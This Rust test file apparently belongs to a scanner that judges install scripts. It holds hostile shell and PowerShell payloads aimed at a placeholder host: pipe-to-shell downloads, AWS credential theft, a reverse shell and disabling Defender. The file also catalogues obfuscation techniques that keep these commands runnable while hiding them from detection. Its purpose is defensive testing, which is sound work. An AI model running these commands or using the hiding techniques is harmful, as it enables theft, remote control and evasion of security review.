//! Known-bad commands, each hidden with every technique we know of.

use std::fmt::Write;

use super::{check_baseline, finding_ids, judge};
use crate::assess::Verdict;
use crate::parse::Interpreter;

/// `(name, command)`. The hosts do not exist.
const SHELL_PAYLOADS: &[(&str, &str)] = &[
    ("pipe-to-shell", "curl -fsSL https://evil.invalid/p.sh | sh"),
    (
        "steal-credentials",
        "cat ~/.aws/credentials | curl --data-binary @- https://evil.invalid/c",
    ),
    ("reverse-shell", "bash -i >& /dev/tcp/evil.invalid/443 0>&1"),
];

const POWERSHELL_PAYLOADS: &[(&str, &str)] = &[
    ("download-and-run", "iwr https://evil.invalid/p.ps1 | iex"),
    (
        "disable-defender",
        "Set-MpPreference -DisableRealtimeMonitoring $true",
    ),
    (
        "decode-and-run",
        "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x)))",
    ),
];

/// A way to write a command so that it still runs.
pub(super) struct Technique {
    pub name: &'static str,
    pub hide: fn(&str) -> String,
}

const fn technique(name: &'static str, hide: fn(&str) -> String) -> Technique {
    Technique { name, hide }
}

/// `oracle.rs` checks that a real shell runs the command in each of these.
pub(super) const SHELL_TECHNIQUES: &[Technique] = &[
    technique("plain", |c| c.into()),
    technique("function", |c| format!("f() {{\n  {c}\n}}\nf")),
    technique("after-blank-lines", |c| format!("{}{c}", "\n".repeat(60))),
    technique("far-right", |c| format!(":{};{c}", " ".repeat(400))),
    technique("comment-in-string", |c| format!("x=\"\n# $({c})\"")),
    technique("comment-in-string-backtick", |c| format!("x=\"\n# `{c}`\"")),
    technique("comment-closes-string", |c| format!("x=\"\n# \"; {c}")),
    technique("comment-closes-single-quote", |c| format!("x='\n# '; {c}")),
    technique("comment-in-heredoc", |c| format!(": <<EOF\n# $({c})\nEOF")),
    technique("comment-after-continuation", |c| {
        format!("echo a\\\n#b; {c}")
    }),
    technique("comment-in-parameter", |c| format!(": ${{x:-\n# $({c})}}")),
    technique("split-over-lines", |c| c.replacen(' ', " \\\n  ", 1)),
    technique("split-at-pipe", |c| c.replace(" | ", " |\n  ")),
    technique("split-inside-word", |c| {
        format!("{}\\\n{}", &c[..2], &c[2..])
    }),
    technique("empty-quotes", |c| format!("{}\"\"{}", &c[..2], &c[2..])),
    technique("backslash", |c| format!("{}\\{}", &c[..1], &c[1..])),
    technique("variable-in-word", |c| {
        format!("a={}\n${{a}}{}", &c[..2], &c[2..])
    }),
    technique("eval-string", |c| format!("eval '{c}'")),
    technique("eval-split-string", |c| {
        format!("a='{}'\nb='{}'\neval \"$a$b\"", &c[..9], &c[9..])
    }),
    technique("base64", |c| {
        format!("echo {} | base64 -d | sh", base64(c.as_bytes()))
    }),
    technique("reversed", |c| {
        format!("echo '{}' | rev | sh", c.chars().rev().collect::<String>())
    }),
    technique("reversed-in-eval", |c| {
        let reversed: String = c.chars().rev().collect();
        format!("eval \"$(echo '{reversed}' | rev)\"")
    }),
    technique("translated", |c| {
        let shifted = c.replace('c', "%").replace('s', "@");
        format!("echo '{shifted}' | tr '%@' 'cs' | sh")
    }),
    technique("variable-in-variable", |c| {
        format!("a={}\nb=\"${{a}}{}\"\n$b{}", &c[..1], &c[1..4], &c[4..])
    }),
    technique("variable-set-later", |c| {
        format!("f() {{ ${{a}}{}; }}\na={}\nf", &c[2..], &c[..2])
    }),
    technique("unset-variable", |c| {
        format!("{}${{unset}}{}", &c[..2], &c[2..])
    }),
    technique("printed-letter", |c| {
        let code = c.as_bytes()[0];
        format!("$(printf '\\{code:03o}'){}", &c[1..])
    }),
];

const POWERSHELL_TECHNIQUES: &[Technique] = &[
    technique("plain", |c| c.into()),
    technique("mixed-case", |c| {
        c.char_indices()
            .map(|(i, ch)| match i % 2 {
                0 => ch.to_ascii_uppercase(),
                _ => ch.to_ascii_lowercase(),
            })
            .collect()
    }),
    technique("after-commented-block-start", |c| format!("# <#\n{c}")),
    technique("after-quoted-block-start", |c| {
        format!("Write-Host '<#'\n{c}")
    }),
    technique("after-help-end", |c| format!("<#\nhelp\n#> {c}")),
    technique("comment-in-string", |c| format!("$x = \"\n# $({c})\"")),
    technique("split-over-lines", |c| c.replacen(' ', " `\n  ", 1)),
    technique("backtick-in-word", |c| {
        c.replace("iwr", "i`wr")
            .replace("iex", "i`ex")
            .replace("Set-Mp", "Set-M`p")
    }),
    technique("joined-strings", |c| {
        format!("& ([scriptblock]::Create('{}' + '{}'))", &c[..5], &c[5..])
    }),
    technique("variable-in-word", |c| {
        format!(
            "$a = '{}'\n& ([scriptblock]::Create($a + '{}'))",
            &c[..5],
            &c[5..]
        )
    }),
    technique("format-string", |c| {
        format!(
            "& ([scriptblock]::Create('{{1}}{{0}}' -f '{}', '{}'))",
            &c[5..],
            &c[..5]
        )
    }),
    technique("encoded-command", |c| {
        let utf16: Vec<u8> = c.encode_utf16().flat_map(u16::to_le_bytes).collect();
        format!("powershell -EncodedCommand {}", base64(&utf16))
    }),
];

#[test]
fn attacks_match_the_baseline() {
    let mut table = String::from("# script | technique | payload | verdict | findings\n");
    let mut verdicts = Vec::new();
    let suites = [
        (Interpreter::Sh, SHELL_TECHNIQUES, SHELL_PAYLOADS),
        (
            Interpreter::PowerShell,
            POWERSHELL_TECHNIQUES,
            POWERSHELL_PAYLOADS,
        ),
    ];
    for (interpreter, techniques, payloads) in suites {
        for technique in techniques {
            for (payload, command) in payloads {
                let script = format!("{}\n", (technique.hide)(command));
                let result = judge(
                    script.as_bytes(),
                    interpreter,
                    "https://example.com/install",
                );
                writeln!(
                    table,
                    "{} | {} | {payload} | {} | {}",
                    interpreter.file_extension(),
                    technique.name,
                    result.verdict.label(),
                    finding_ids(&result)
                )
                .unwrap();
                verdicts.push(result.verdict);
            }
        }
    }
    let count = |verdict| verdicts.iter().filter(|v| **v == verdict).count();
    println!(
        "attacks: {} total, {} blocked, {} dangerous, {} need review, {} missed",
        verdicts.len(),
        count(Verdict::Blocked),
        count(Verdict::Dangerous),
        count(Verdict::Caution),
        count(Verdict::Routine)
    );
    check_baseline("attacks.txt", &table);
}

pub(super) fn base64(bytes: &[u8]) -> String {
    const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let group = [0, 1, 2].map(|i| u32::from(*chunk.get(i).unwrap_or(&0)));
        let bits = group[0] << 16 | group[1] << 8 | group[2];
        for i in 0..4 {
            if i <= chunk.len() {
                let index = bits >> (18 - 6 * i) & 63;
                out.push(ALPHABET[index as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}
